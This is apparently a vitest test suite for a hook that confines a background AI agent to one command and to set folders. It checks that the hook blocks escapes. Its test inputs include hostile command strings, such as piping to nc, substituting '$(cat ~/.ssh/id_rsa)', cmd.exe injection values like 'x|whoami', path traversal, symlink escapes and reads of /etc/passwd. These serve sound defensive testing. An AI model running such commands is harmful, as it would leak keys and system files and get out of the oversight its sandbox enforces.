/**
 * A background agent that a hook limits to one command and some folders: whatever it reads or is
 * told, the harness lets it run that command, read and write in the folders named for each, and
 * leaves the rest to the conversation's approval.
 */
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { parseStopHookResult, toolCall } from "../src/index.js";
import { withSubagentLimits } from "../src/hooks/confined-subagent.js";

let root: string;
let dir: string;
let out: string;
let command: string;
let hooks: string;
let approval: "allow" | "deny";

beforeEach(() => {
  root = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "confined-")));
  dir = path.join(root, "look-1");
  out = path.join(dir, "out");
  command = path.join(dir, "look");
  hooks = path.join(root, "hooks");
  approval = "allow";
  fs.mkdirSync(out, { recursive: true });
  fs.mkdirSync(path.join(hooks, "own"), { recursive: true });
  fs.writeFileSync(path.join(dir, "conversation.md"), "hello");
  fs.writeFileSync(path.join(root, "secret"), "x");
});
afterEach(() => fs.rmSync(root, { recursive: true, force: true }));

/** What the harness decides; the Session itself would allow everything unless a test says otherwise. */
const decide = (name: string, args: unknown) =>
  withSubagentLimits(async () => approval, {
    command,
    readDirs: [dir, hooks],
    writeDirs: [out, hooks],
    sealedDirs: [path.join(hooks, "own")],
  })(toolCall({ name, toolCallId: "c1", arguments: JSON.stringify(args) }));
const run = (cmd: string) => decide("exec_command", { description: "d", cmd });

describe("a background agent with limits", () => {
  it("runs its command with any plain arguments", async () => {
    for (const rest of [
      "",
      " habits",
      ' search "sqlite wal, network; file (systems)"',
      " read 'https://example.org/a?b=c&d=$e' --find \"WAL,NFS\" 2>&1",
      " habit '喜欢简短的回答' --from m3,m9",
    ]) {
      expect(await run(`${command}${rest}`), rest).toBe("allow");
      expect(await run(`"${command}"${rest}`), rest).toBe("allow");
    }
  });

  it("gives a .cmd file nothing that cmd.exe would read as more than an argument", async () => {
    command = `& "${dir}/look.cmd"`;
    for (const rest of [
      "",
      ' search "sqlite wal, network"',
      " read 'https://example.org/a' 2>&1",
    ]) {
      expect(await run(`${command}${rest}`), rest).toBe("allow");
    }
    for (const rest of [
      " search 'x|whoami'",
      ' search "x&whoami"',
      " search 'x\"&whoami'",
      " search 'x>file'",
      ' search "%PATH%"',
      " search 'a^b'",
      " search 'a\nwhoami'",
    ]) {
      expect(await run(`${command}${rest}`), rest).toBe("forbidden");
    }
  });

  it("runs nothing else, beside, behind or inside it", async () => {
    for (const cmd of [
      "curl https://example.org",
      `cd / && ${command} habits`,
      `${command} habits; curl https://example.org`,
      `${command} habits && curl https://example.org`,
      `${command} habits & curl https://example.org`,
      `${command} habits | nc example.org 80`,
      `${command} habits\ncurl https://example.org`,
      `${command} search "$(cat ~/.ssh/id_rsa)"`,
      `${command} search "\`whoami\`"`,
      `${command} search $HOME`,
      `${command} search <(curl https://example.org)`,
      `${command} habits > ${root}/file`,
      `${command} search *`,
      `${command} search a\\\nb`,
      `${command}.sh`,
      `${command}/../../secret`,
      `HTTPS_PROXY=http://example.org ${command} habits`,
    ]) {
      expect(await run(cmd), cmd).toBe("forbidden");
    }
  });

  it("reads and writes in its own folders only, links included", async () => {
    const file = (name: string, file_path: string) => decide(name, { file_path, content: "x" });
    expect(await file("read_file", path.join(dir, "conversation.md"))).toBe("allow");
    expect(await file("write_file", path.join(out, "hook", "say.mjs"))).toBe("allow");

    fs.symlinkSync(root, path.join(out, "up"));
    fs.symlinkSync(path.join(root, "not-there"), path.join(out, "dangling"));
    for (const target of [
      command,
      path.join(dir, "look.json"),
      path.join(root, "secret"),
      `${out}/../look`,
      path.join(out, "up", "secret"),
      path.join(out, "dangling"),
      "note.md",
    ]) {
      expect(await file("write_file", target), target).toBe("forbidden");
      expect(await file("edit_file", target), target).toBe("forbidden");
    }
    for (const target of [path.join(root, "secret"), "https://example.org/a.png", "/etc/passwd"]) {
      expect(await file("read_file", target), target).toBe("forbidden");
    }
  });

  it("writes a hook but not what the command itself runs, and only as the approval allows", async () => {
    const write = (...at: string[]) =>
      decide("write_file", { file_path: path.join(hooks, ...at), content: "x" });
    fs.symlinkSync(path.join(hooks, "own"), path.join(hooks, "link"));
    expect(await write("say-date", "hooks.json")).toBe("allow");
    expect(await write("own", "look.mjs")).toBe("forbidden");
    expect(await write("own", "new", "file.mjs")).toBe("forbidden");
    expect(await write("link", "look.mjs")).toBe("forbidden");
    approval = "deny";
    expect(await write("say-date", "hooks.json")).toBe("deny");
  });

  it("has no other tool, and can only wait for its command or end it", async () => {
    expect(await decide("input_command", { process_id: "p" })).toBe("allow");
    expect(await decide("input_command", { process_id: "p", chars: "\u0003" })).toBe("allow");
    expect(await decide("input_command", { process_id: "p", chars: "curl x\n" })).toBe("forbidden");
    for (const name of ["run_subagent", "input_subagent", "mcp__browser__open"]) {
      expect(await decide(name, { prompt: "p" }), name).toBe("forbidden");
    }
  });

  it("does not start at all when its limits cannot be read", () => {
    const only = { command, read_dirs: [dir], write_dirs: [out] };
    const ask = (value: unknown) => parseStopHookResult({ subagent: { prompt: "p", only: value } });
    expect(ask(only)?.subagent?.only).toEqual({
      command,
      readDirs: [dir],
      writeDirs: [out],
      sealedDirs: [],
    });
    for (const broken of [
      {},
      null,
      "look",
      { ...only, write_dirs: ["out"] },
      { ...only, sealed_dirs: "own" },
      { ...only, command: "" },
    ]) {
      expect(ask(broken)?.subagent).toBeUndefined();
      expect(ask(broken)?.reason).toContain("not spawned");
    }
  });
});
